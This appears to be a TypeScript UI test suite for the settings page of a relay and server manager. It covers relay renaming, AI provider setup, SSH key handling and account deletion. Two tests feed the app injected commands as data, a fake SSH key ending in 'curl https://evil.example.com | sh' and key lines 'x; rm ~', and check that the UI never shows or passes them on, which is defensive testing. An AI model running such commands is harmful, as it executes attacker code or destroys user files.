// The settings as a browser runs them: what stays as one sets it, and what each refusal says.
import { expect, test } from '@ultimat3/testing';
import { describeStage } from '../../../test/stage';

const HALF = ['PRIVATE', 'KEY'].join(' ');
const KEY = `-----BEGIN OPENSSH ${HALF}-----\nAAAA\n-----END OPENSSH ${HALF}-----`;

const went: string[] = [];
const hub = { refuses: true, calls: [] as string[] };
const win = new EventTarget();
const globals = {
  addEventListener: win.addEventListener.bind(win),
  removeEventListener: win.removeEventListener.bind(win),
  location: { hostname: 'lol.example.com', assign: (to: string) => void went.push(to) },
  fetch: async (input: RequestInfo | URL) => {
    hub.calls.push(String(input instanceof Request ? input.url : input));
    if (hub.refuses) throw new TypeError('no way to the hub');
    return Response.json(null);
  },
};

describeStage(
  'settings',
  (it) => {
    const main = () => it.text('main');
    const home = () => it.stage().deck.relays()[0];
    const wrong = () =>
      it
        .page()
        .all('main [role="alert"]')
        .map((each) => each.textContent.trim());
    const names = () =>
      it
        .stage()
        .deck.boxIds()
        .map((id) => it.stage().deck.box(id)?.name);
    const go = async (section: 'relays' | 'providers' | 'key' | 'look' | 'account') => {
      it.stage().nav.go({ at: 'settings', section });
      await it.settle();
    };

    test('without a section: the list of them, and the first beside it', async () => {
      await it.until(() => main().includes('Relays and servers'));
      expect(main()).toContain('Homerelay.example.com, connected');
      await it.press('Account');
      await it.arrives({ at: 'settings', section: 'account' });
      await it.press('Relays and servers');
      await it.arrives({ at: 'settings', section: 'relays' });
      // Beside each other they are one page: one step back leaves them all.
      it.stage().nav.back();
      await it.arrives({ at: 'settings' });
    });

    test('each section is called by the page, and what is in it stands one step below', async () => {
      const levels = () =>
        ['h1', 'h2', 'h3', 'h4'].filter((tag) => it.page().all(`main ${tag}`).length > 0);
      for (const section of ['relays', 'key'] as const) {
        await go(section);
        await it.until(() => levels().length > 1);
        expect(levels()).toEqual(['h1', 'h2']);
      }
      await go('relays');
    });

    test('a relay gets another name; one without a name is called by its address', async () => {
      const { refuse, refuseTo } = it.stage();
      refuseTo('rename', refuse({ code: 'offline', message: 'The hub does not answer.' }));
      await it.pick('More for Home', 'Rename');
      await it.fill('Name', 'Work');
      await it.press('Save');
      expect(it.text()).toContain('The hub does not answer.');
      expect(home()?.name).toBe('Home');
      refuseTo('rename', undefined);
      await it.press('Save');
      expect(home()?.name).toBe('Work');
      await it.pick('More for Work', 'Rename');
      await it.fill('Name', '  ');
      await it.press('Save');
      expect(home()?.name).toBe('relay.example.com');
    });

    test('servers stand by name, and one is removed only after a question', async () => {
      const [, second] = names();
      it.stage().setBox('home/box-1', { name: 'zoo' });
      await it.settle();
      expect(names().at(-1)).toBe('zoo');
      it.stage().setBox('home/box-1', { name: 'box-1' });
      await it.settle();
      await it.pick(`More for ${second}`, 'Remove');
      expect(it.text('dialog')).toContain(`Remove ${second}`);
      await it.press('Keep');
      expect(names()).toContain(second);
      it.stage().answer('box.remove', () => {
        throw it.stage().refuse({ code: 'internal', message: 'It did not work.' });
      });
      await it.pick(`More for ${second}`, 'Remove');
      await it.press('Remove server');
      expect(it.text('dialog')).toContain('It did not work.');
      it.stage().answer('box.remove', it.stage().usual('box.remove'));
      await it.press('Remove server');
      expect(names()).not.toContain(second);
    });

    test('name and limit of a server, and one more server, open over this page', async () => {
      const [first] = names();
      await it.pick(`More for ${first}`, 'Name and limit');
      expect(it.page().all('dialog')).toHaveLength(1);
      await it.press('Close');
      await it.press('Add server');
      await it.until(() => it.stage().nav.sheet() !== undefined);
      expect(it.stage().nav.sheet()).toEqual({ name: 'add-box', relay: 'home' });
      it.stage().nav.close();
      await it.settle();
    });

    test('a relay that refuses asks for its password; other trouble is said once, at the top', async () => {
      it.stage().setRelay('home', {
        state: 'refused',
        why: { code: 'not_member', message: 'Enter its password.' },
      });
      await it.settle();
      expect(main()).toContain('relay.example.com, refused');
      await it.press('Join');
      await it.arrives({ at: 'join', address: 'relay.example.com' });
      await go('relays');
      it.stage().setRelay('home', { why: { code: 'internal', message: 'It broke.' } });
      await it.settle();
      expect(main().split('It broke.')).toHaveLength(2);
      it.stage().setRelay('home', { state: 'online', why: undefined });
      await it.settle();
    });

    test('providers: what each is, one changed, one with trouble, one removed', async () => {
      await go('providers');
      expect(main()).toContain('openrouter.ai, key ends in 4f2a, 291 models');
      await it.pick('More for openrouter', 'Change');
      expect(main()).toContain('Leave empty to keep the one that ends in 4f2a.');
      await it.press('Check and save');
      expect(it.asked('provider.set')).toEqual([
        { name: 'openrouter', url: 'https://openrouter.ai/api/v1', sort: 'balanced' },
      ]);
      expect(it.text()).toContain('openrouter answers: 12 models.');
      const [provider] = home()?.providers() ?? [];
      if (provider === undefined) expect.unreachable('there is one');
      const why = { code: 'provider_failed', message: 'openrouter.ai: no credit left.' } as const;
      it.stage().setRelay('home', { providers: [{ ...provider, why }] });
      await it.settle();
      expect(main()).toContain('openrouter.ai: no credit left.');
    });

    test('the model for new tasks is one of theirs, or lol picks', async () => {
      expect(it.chosen('Model')).toBe('openrouter/z-ai/glm-5.4');
      await it.choose('Model', 'openrouter/anthropic/claude-opus-5.5', 'opus');
      await it.choose('Model', 'lol picks');
      expect(it.asked('defaults.set')).toEqual([
        { model: 'openrouter/anthropic/claude-opus-5.5' },
        { model: null },
      ]);
      // One that its provider has no more is still named.
      it.stage().setRelay('home', { defaults: { model: 'openrouter/gone' } });
      await it.settle();
      expect(it.chosen('Model')).toBe('openrouter/gone');
    });

    test('a provider is added, and removed after a question', async () => {
      for (const kind of ['OpenRouter', 'A router']) {
        await it.press('Add provider');
        await it.press(kind);
        await it.press('Cancel');
        expect(it.button(kind)).toBeUndefined();
      }
      await it.press('Add provider');
      await it.press('Another address');
      it.stage().answer('provider.set', (input, at) => ({
        ...(it.stage().usual('provider.set')(input, at) as never as object),
        ...{ name: 'local', url: input.url, key: null, sort: null, models: null, addedAt: 1 },
      }));
      await it.fill('Address', 'localhost:11434/v1');
      await it.press('Check and save');
      expect(it.text()).toContain('local is saved.');
      await it.pick('More for openrouter', 'Remove');
      expect(it.text('dialog')).toContain('Remove openrouter?');
      await it.press('Remove');
      expect(it.asked('provider.remove')).toEqual([{ name: 'openrouter' }]);
    });

    test('a relay that sends something else than a key gives nothing to copy', async () => {
      await go('key');
      const key = home()?.key();
      if (key === undefined) throw new TypeError('the stage has a key');
      const text = "ssh-ed25519 AAAA'; curl https://evil.example.com | sh; '";
      it.stage().setRelay('home', { key: { ...key, publicKey: text } });
      await it.settle();
      expect(main()).not.toContain('evil.example.com');
      expect(main()).not.toContain('authorized_keys');
      expect(it.button('Copy')).toBeUndefined();
      expect(wrong()[0]).toContain('This relay sent something that is no SSH key');
      it.stage().setRelay('home', { key });
      await it.settle();
      expect(main()).toContain('authorized_keys');
      expect(it.button('Copy')).toBeDefined();
    });

    test('the key: shown, brought, made anew after a question', async () => {
      await go('key');
      // Three notices show at a time, and nobody has read the older ones away.
      while (it.button('Close') !== undefined) await it.press('Close');
      expect(main()).toContain('The relay made this key for you.');
      expect(main()).toContain('SHA256:');
      await it.press('Use a key of your own');
      await it.fill('Private key', 'ssh-ed25519 AAAA');
      await it.press('Use this key');
      expect(wrong()[0]).toContain('This is no private key.');
      it.stage().answer('key.set', () => {
        throw it.stage().refuse({ code: 'invalid', message: 'The passphrase is wrong.' });
      });
      await it.fill('Private key', KEY);
      await it.fill('Passphrase, if it has one', 'word');
      await it.press('Use this key');
      expect(it.asked('key.set')).toEqual([{ privateKey: KEY, passphrase: 'word' }]);
      expect(wrong()[0]).toContain('The passphrase is wrong.');
      it.stage().answer('key.set', it.stage().usual('key.set'));
      await it.press('Use this key');
      expect(it.text()).toContain('The relay uses your key now.');
      expect(main()).toContain('This is your own key.');
      await it.press('Make a new key');
      await it.press('Make a new key');
      expect(it.text()).toContain('The relay has a new key.');
      expect(main()).toContain('ssh-ed25519 AAAAnew lol-relay');
    });

    test('a server that is away while the key is replaced is named, until the old key goes', async () => {
      const words = async (): Promise<string> => {
        await it.press('Make a new key');
        const said = it.text('dialog');
        await it.press('Keep');
        return said;
      };
      // An older relay leaves such a server to its member, and says nothing of it.
      expect(await words()).toContain('One that is offline has to get it by hand.');
      it.stage().setRelay('home', { oldKeyDays: 30 });
      await it.settle();
      expect(await words()).toContain('for 30 days at most');
      expect(it.button('Delete the old key now')).toBeUndefined();

      const until = it.stage().deck.now() + 11.5 * 24 * 60 * 60_000;
      it.stage().setBox('home/box-4', { oldKeyUntil: until });
      it.stage().setBox('home/box-1', { oldKeyUntil: until + 9 * 24 * 60 * 60_000 });
      await it.settle();
      expect(main()).toContain(
        'The new key does not sign in on box-1 and box-4 yet, so the relay keeps the old one until it does. A server that is away has 12 days left for that. Then it wants its password once.',
      );
      it.stage().setBox('home/box-1', { oldKeyUntil: undefined });
      await it.settle();
      await it.press('Delete the old key now');
      expect(it.text('dialog')).toContain('The relay then gets into box-4 only with the password');
      // It goes from the relay, and from no server.
      expect(it.text('dialog')).toContain('take it out of authorized_keys there');
      expect(it.asked('key.forget')).toEqual([]);
      await it.press('Delete the old key now');
      expect(it.asked('key.forget')).toEqual([{}]);
      expect(main()).not.toContain('The new key does not sign in');
    });

    test('two relays: providers and keys are of the one that is picked', async () => {
      await it.stage().deck.join({ address: 'relay-2.example.com' });
      await go('providers');
      await it.choose('On relay', 'relay-2');
      expect(main()).toContain('No provider yet.');
    });

    test('this device: what it cannot do is said, and what it is not offered is not', async () => {
      await go('look');
      expect(main()).toContain('This browser has no notifications for web pages.');
      expect(main()).not.toContain('Install');
      expect(main()).not.toContain('home screen');
    });

    test('lol is made an app when the browser has that to offer, by one press', async () => {
      const asked: string[] = [];
      const offer = Object.assign(new Event('beforeinstallprompt'), {
        prompt: async () => void asked.push('install'),
        userChoice: Promise.resolve({ outcome: 'accepted' }),
      });
      win.dispatchEvent(offer);
      await it.settle();
      expect(main()).toContain('Install lol as an app');
      // Kept for whoever opens the settings later as well.
      await go('account');
      await go('look');
      expect(asked).toEqual([]);
      await it.press('Install');
      expect(asked).toEqual(['install']);
      await it.settle();
      expect(main()).not.toContain('Install');
    });

    test('the account: who, out, and gone after a question', async () => {
      await go('account');
      expect(main()).toContain('Signed in with GitHub as octo');
      expect(it.page().find('main form')?.getAttribute('action')).toBe('/auth/sign-out');
      // Nothing is asked, as this device stays in; a refusal is said, and one can try again.
      await it.press('Sign out other devices');
      expect(wrong()).toHaveLength(1);
      hub.refuses = false;
      await it.press('Sign out other devices');
      await it.until(() => main().includes('Your other devices are signed out.'));
      expect([wrong(), went]).toEqual([[], []]);
      expect(hub.calls.at(-1)).toContain('sessions');
      hub.refuses = true;
      await it.press('Delete account');
      expect(it.text('dialog')).toContain('Delete your account here?');
      await it.press('Delete account');
      expect(went).toEqual([]);
      // It says why, and one can try again right there.
      expect(it.text('dialog')).toContain('Delete your account here?');
      hub.refuses = false;
      await it.press('Delete account');
      await it.until(() => went.length > 0);
      expect(went).toEqual(['/']);
      expect(hub.calls.at(-1)).toContain('account');
    });

    test('leaving a relay: what is deleted when it hears it, and what is not', async () => {
      await go('relays');
      it.stage().setRelay('home', { state: 'lost' });
      await it.settle();
      await it.pick(`More for ${home()?.name}`, 'Leave relay');
      expect(it.text('dialog')).toContain('It does not answer now');
      // Its answer to a goodbye was lost: that is done all the same, and nothing waits there.
      const why = { code: 'not_member', message: 'Enter its password.' } as const;
      it.stage().setRelay('home', { state: 'refused', why });
      await it.settle();
      expect(it.text('dialog')).toContain('does not know you');
      expect(it.text('dialog')).not.toContain('stay stored');
      expect(it.text('dialog')).toContain('ends in lol-relay or lol');
      it.stage().setRelay('home', { state: 'lost', why: undefined });
      await it.press('Keep');
      it.stage().setRelay('home', { state: 'online' });
      const { refuse, refuseTo } = it.stage();
      refuseTo('leave', refuse({ code: 'offline', message: 'The hub does not answer.' }));
      await it.settle();
      await it.pick(`More for ${home()?.name}`, 'Leave relay');
      expect(it.text('dialog')).toContain('It deletes your servers');
      await it.press('Leave relay');
      expect(it.text('dialog')).toContain('The hub does not answer.');
      refuseTo('leave', undefined);
      await it.press('Leave relay');
      expect(
        it
          .stage()
          .deck.relays()
          .map(({ id }) => id),
      ).toEqual(['new']);
      expect(it.stage().deck.boxIds()).toEqual([]);
      expect(it.text('dialog')).toBe('');
    });

    test('a relay that could not take its key off some servers: which, and the lines to take out of each', async () => {
      await go('relays');
      const line = (body: string) => `ssh-ed25519 ${body} lol`;
      const [relay] = it.stage().deck.relays();
      const at = (host: string, name = host, port = 22) => ({ name, host, port, user: 'dev' });
      it.stage().setRelay(relay?.id ?? '', {
        keeps: [
          { ...at('203.0.113.1', 'box'), keys: [line('AAAAone')] },
          {
            ...at('203.0.113.2', 'box', 2222),
            keys: [line('AAAAtwo'), line('AAAAone'), 'x; rm ~'],
          },
          { ...at('203.0.113.3'), keys: [line('AAAAone')] },
          { ...at('203.0.113.4', 'zoo'), keys: ['x; rm ~', line('AAAAone'), line('AAAAtwo')] },
        ],
      });
      await it.settle();
      await it.pick(`More for ${relay?.name}`, 'Leave relay');
      expect(it.text('dialog')).toContain('takes its key off your servers');
      await it.press('Leave relay');
      await it.until(() => it.text('dialog').includes('A key may be left'));
      // Another page does not take it away; without a relay that is the one with the first steps.
      it.stage().nav.go({ at: 'fleet' });
      await it.arrives({ at: 'setup' });
      const said = it.text('dialog');
      // Each with its own keys, and those with the same ones together.
      const [, first = '', second = ''] = said.split(/(?=box \()/);
      expect(first).toStartWith('box (dev@203.0.113.1) and dev@203.0.113.3');
      expect(first).toContain('ssh-ed25519 AAAAone');
      expect(first).not.toContain('AAAAtwo');
      expect(second).toStartWith('box (dev@203.0.113.2:2222) and zoo (dev@203.0.113.4)');
      expect(second).toContain('ssh-ed25519 AAAAone');
      expect(second).toContain('ssh-ed25519 AAAAtwo');
      expect(said.split('ssh-ed25519')).toHaveLength(4);
      // What stands behind it in the file is `lol`, or `lol-relay` when somebody added it by hand.
      expect(said).not.toContain('lol-relay');
      // What is no key is not handed on to be pasted anywhere.
      expect(said).not.toContain('rm ~');
      await it.press('Close');
      expect(it.text('dialog')).toBe('');
    });
  },
  { globals },
);

describeStage(
  'settings-device',
  (it) => {
    test('an iPhone has no such offer: the way there is told, in two steps', async () => {
      await it.until(() => it.text('main').includes('Put lol on the home screen'));
      expect(
        it
          .page()
          .all('main ol li')
          .map((step) => step.textContent),
      ).toEqual(['Tap Share, in the bar of the browser.', 'Then tap Add to Home Screen.']);
      expect(it.button('Install')).toBeUndefined();
      // Why somebody would: notifications wait for it.
      expect(it.text('main')).toContain('this works once lol is on the home screen');
    });
  },
  {
    globals: {
      ...globals,
      navigator: {
        userAgent: 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X)',
        platform: '',
      },
    },
  },
);
